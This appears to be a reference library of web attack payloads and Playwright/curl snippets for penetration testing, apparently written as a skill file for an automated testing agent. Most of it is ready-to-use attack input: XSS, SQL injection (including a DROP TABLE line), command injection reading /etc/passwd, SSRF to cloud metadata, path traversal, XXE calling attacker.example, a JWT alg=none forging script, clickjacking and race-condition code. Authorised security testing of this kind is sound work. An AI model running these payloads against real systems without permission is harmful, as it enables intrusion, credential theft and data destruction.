# Payloads and Playwright Snippets Library

Use these payloads as a starting point and adapt them to the target endpoint and technology stack. Always capture the exact request and response as your PoC.

## XSS

```html
<script>alert(document.domain)</script>
<img src=x onerror=alert(document.domain)>
"><svg/onload=alert(document.domain)>
'"><script>alert(1)</script>
javascript:alert(1)
```

Filter/escaping bypasses (benign diagnostic markers with zero outbound data exfiltration):
```html
<svg onload=alert(1)>
<img src=x onerror="console.log(document.domain)">
<iframe srcdoc="<script>alert(document.domain)</script>">
```

For DOM XSS, trace how `location.hash`/`location.search` reach `innerHTML`/`eval`.

## SQL Injection (Confirmation)

```sql
' OR '1'='1
' OR '1'='1'--
' OR '1'='1'#
' UNION SELECT null--
1; DROP TABLE users;--
```

Indicators: altered result sets, authentication bypass, HTTP 500 errors exposing SQL syntax, or measurable response time differences. Never execute destructive statements (`DROP`) — perform read-only verification only.

## NoSQL and ORM Operator Injection (Mongo, Prisma, Sequelize, Django ORM)

```json
{"username": {"$ne": null}, "password": {"$ne": null}}
{"$where": "1==1"}
{"token": {"not": null}}
{"token": {"startsWith": ""}}
```

## Command Injection

```bash
; id
&& whoami
| cat /etc/passwd
$(whoami)
`whoami`
```

## SSRF

```text
http://127.0.0.1:{port}
http://localhost
http://169.254.169.254/latest/meta-data/
http://[::1]
http://0.0.0.0
http://2130706433
```

To prove exploitation, run a local HTTP listener (`python -m http.server 8000` or `python3 -m http.server 8000` — works cross-platform on Linux/macOS/Windows) or target a known internal route and compare response content/timing.

## Path Traversal (Linux / macOS / Windows)

```text
../../../../etc/passwd
..%2f..%2f..%2f..%2fetc%2fpasswd
....//....//....//etc/passwd
%2e%2e%2f%2e%2e%2f
..\..\..\..\Windows\win.ini
..%5c..%5c..%5c..%5cWindows%5cwin.ini
```

## XXE (Only If the Application Parses XML/SOAP/SVG)

```xml
<?xml version="1.0"?>
<!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>
```

URL variant instead of a local file (blind XXE / out-of-band via your own listener):

```xml
<?xml version="1.0"?>
<!DOCTYPE root [<!ENTITY xxe SYSTEM "http://attacker.example/xxe">]>
<root>&xxe;</root>
```

SVG variant (when SVG uploads are processed by an XML parser):

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>
<svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>
```

Indicator: file contents or your listener's response appear in the application response or logs. Never target sensitive host files via `file://` outside your own isolated test environment.

## SSTI (Server-Side Template Injection)

Benign diagnostic probes across ecosystems (non-destructive markers confirming template expression evaluation):

```text
# Universal arithmetic probes
${7*7}
{{7*7}}
<%= 7*7 %>
#{7*7}
@(7*7)
[[${7*7}]]

# Distinguishing Jinja2 (Python) from Twig (PHP) with {{7*'7'}}:
# Jinja2 returns '7777777', Twig returns '49'
{{7*'7'}}

# Thymeleaf / Spring SpEL (Java)
[[${7*7}]]

# FreeMarker / Velocity (Java), Mako (Python)
${7*7}

# EJS (Node.js), ERB (Ruby)
<%= 7*7 %>

# Pug (Node.js), Slim / Haml (Ruby)
#{7*7}

# Razor (.NET)
@(7*7)
```

If the evaluated result (`49` or `7777777`) is rendered instead of the literal input string, user input is concatenated into the template prior to compilation and SSTI is confirmed.

## Prototype Pollution (JavaScript / TypeScript Only)

In JSON request bodies passed into deep recursive object merge helpers (`lodash.merge`, `_.defaultsDeep`, `jQuery.extend(true, ...)`, custom recursive merge; shallow `Object.assign` does not pollute `Object.prototype`):

```json
{"__proto__": {"polluted": "1"}}
{"constructor": {"prototype": {"isAdmin": true}}}
```

Verifying impact: after sending the payload, trigger creation of a fresh plain object in the application (for example, via a subsequent request) and check whether the unexpected property (`polluted`/`isAdmin`) appears on it — confirming `Object.prototype` pollution. DoS variant note: `{"__proto__": {"toString": null}}` can crash serialization across unrelated parts of the process.

## Open Redirect

```text
//evil.example
/\evil.example
https:evil.example
{protocol}://{domain}@evil.example
{protocol}://{domain}.evil.example
/%2f%2fevil.example
```

Test in parameters such as `redirect`, `next`, `returnUrl`, `continue`, and `redirect_uri`. Indicator: the browser or server redirects to an external domain instead of the expected destination.

## Clickjacking PoC

When `X-Frame-Options` and CSP `frame-ancestors` are missing, save and open the HTML below locally, replacing the URL with a target page that performs a sensitive action:

```html
<!DOCTYPE html>
<html>
<head><style>
  iframe { opacity: 0.0001; position: absolute; top: 0; left: 0; width: 100%; height: 100%; z-index: 2; }
  button { position: absolute; top: 300px; left: 300px; z-index: 1; }
</style></head>
<body>
  <button>Click me</button>
  <iframe src="{protocol}://{domain}:{port}/account/delete"></iframe>
</body>
</html>
```

If the target action button inside the iframe aligns beneath the visible decoy button and receives clicks, clickjacking is confirmed.

## JWT `alg=none` (Step-by-Step Guide)

1. Split the JWT on `.` into three parts: `header.payload.signature`.
2. Base64url-decode `header` — e.g., `{"alg":"HS256","typ":"JWT"}`.
3. Replace it with `{"alg":"none","typ":"JWT"}` and Base64url-encode it back **without** `=` padding.
4. Base64url-decode `payload`, modify target claims (e.g., `role`/`userId`), and re-encode the same way.
5. Reassemble the token as `header.payload.` — keeping the trailing dot and an **empty** third segment (or omitting the trailing dot, depending on parser implementation).
6. Send the forged token in `Authorization: Bearer <token>` — if the server accepts it without verifying a signature, the vulnerability is confirmed.

```python
import base64, json

def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).decode().rstrip("=")

header = b64url(json.dumps({"alg": "none", "typ": "JWT"}).encode())
payload = b64url(json.dumps({"sub": "1", "role": "admin"}).encode())
forged_token = f"{header}.{payload}."
print(forged_token)
```

## GraphQL

Introspection query (checking whether the full API schema is exposed in production):

```graphql
{
  __schema {
    types {
      name
      fields { name }
    }
  }
}
```

Alias-based batching (executing multiple calls to the same resolver inside a single HTTP request to bypass per-request rate limits):

```graphql
query {
  a: login(email: "a@b.c", password: "guess1") { token }
  b: login(email: "a@b.c", password: "guess2") { token }
  c: login(email: "a@b.c", password: "guess3") { token }
}
```

## Race Condition / TOCTOU

Firing identical state-changing requests concurrently (e.g., coupon redemption / balance deduction) to test for race conditions:

```python
import asyncio
from playwright.async_api import async_playwright

async def fire(ctx, url, token):
    return await ctx.request.post(url, headers={"Authorization": f"Bearer {token}"})

async def main():
    async with async_playwright() as p:
        browser = await p.chromium.launch()
        ctx = await browser.new_context()
        url = "{protocol}://{domain}:{port}/api/coupons/APPLY10/redeem"
        token = "<token>"
        results = await asyncio.gather(*[fire(ctx, url, token) for _ in range(20)])
        print([r.status for r in results])
        await browser.close()

asyncio.run(main())
```

Indicator: the coupon is redeemed more than once or the balance is deducted inaccurately — compare the final resource state against the expected single application.

## User Enumeration / Auth

Compare login, registration, and password recovery responses for existing versus non-existent users (HTTP status code, error message text, and response timing).

## File Upload (Checking Safe Delivery of SVG / HTML)

Minimal benign SVG to verify whether the server serves uploaded files with `Content-Type: image/svg+xml` / `text/html` without `Content-Disposition: attachment` and `X-Content-Type-Options: nosniff`:

```xml
<svg xmlns="http://www.w3.org/2000/svg" onload="console.log(document.domain)"/>
```

## Playwright Snippets

In all snippets below, substitute the actual target URL `{protocol}://{domain}:{port}` (test environment, staging, prod, or local instance; omit `:{port}` when using standard ports 80/443).

Starting a local server via the `webapp-testing` skill (used only when the target is not already running and needs to be started locally):
```bash
python scripts/with_server.py --server "<API start command>" --port {api_port} --server "<frontend start command>" --port {ui_port} -- python probe.py
```

Intercepting and inspecting headers/responses:
```python
from playwright.sync_api import sync_playwright

with sync_playwright() as p:
    browser = p.chromium.launch(headless=True)
    page = browser.new_page()
    page.route("**/*", lambda route: route.continue_())
    page.on("response", lambda r: print(r.status, r.url, r.headers))
    page.goto("{protocol}://{domain}:{port}")
    page.wait_for_load_state("networkidle")
    browser.close()
```

Sending a raw HTTP request with arbitrary headers (bypassing browser header restrictions):
```python
from playwright.sync_api import sync_playwright

with sync_playwright() as p:
    browser = p.chromium.launch(headless=True)
    ctx = browser.new_context()
    req = ctx.request.post(
        "{protocol}://{domain}:{port}/api/auth/login",
        headers={"Content-Type": "application/json", "Origin": "https://evil.example"},
        data='{"email":"a@b.c","password":"wrong"}',
    )
    print(req.status, req.headers, req.body())
    browser.close()
```

Testing IDOR (user A requesting user B's resource):
```python
req = ctx.request.get(
    "{protocol}://{domain}:{port}/api/items/<B_id>",
    headers={"Authorization": "Bearer <token_A>"},
)
print(req.status, req.body())
```

Testing rate limiting (N consecutive requests):
```python
for i in range(20):
    req = ctx.request.post("{protocol}://{domain}:{port}/api/auth/login",
                           data='{"email":"a@b.c","password":"wrong"}')
    print(i, req.status)
```

Spoofing `Origin` to test CORS (checking arbitrary origin reflection, prefix/suffix bypasses, and `Origin: null` paired with `access-control-allow-credentials`):
```python
for origin in (
    "https://evil.example",
    "{protocol}://{domain}.evil.example",
    "{protocol}://evil{domain}",
    "null",
):
    resp = ctx.request.get("{protocol}://{domain}:{port}/api/private",
                           headers={"Origin": origin})
    print(
        origin,
        resp.headers.get("access-control-allow-origin"),
        resp.headers.get("access-control-allow-credentials"),
    )
```

## curl Equivalents (Fast, Headless; in Windows PowerShell Use `curl.exe` or Run from `bash`)

```bash
curl -i -X POST {protocol}://{domain}:{port}/api/auth/login -H "Content-Type: application/json" -d '{"email":"a@b.c","password":"wrong"}'
curl -i {protocol}://{domain}:{port}/api/items/<id> -H "Authorization: Bearer <token>"
curl -i -H "Origin: https://evil.example" {protocol}://{domain}:{port}/api/private
```
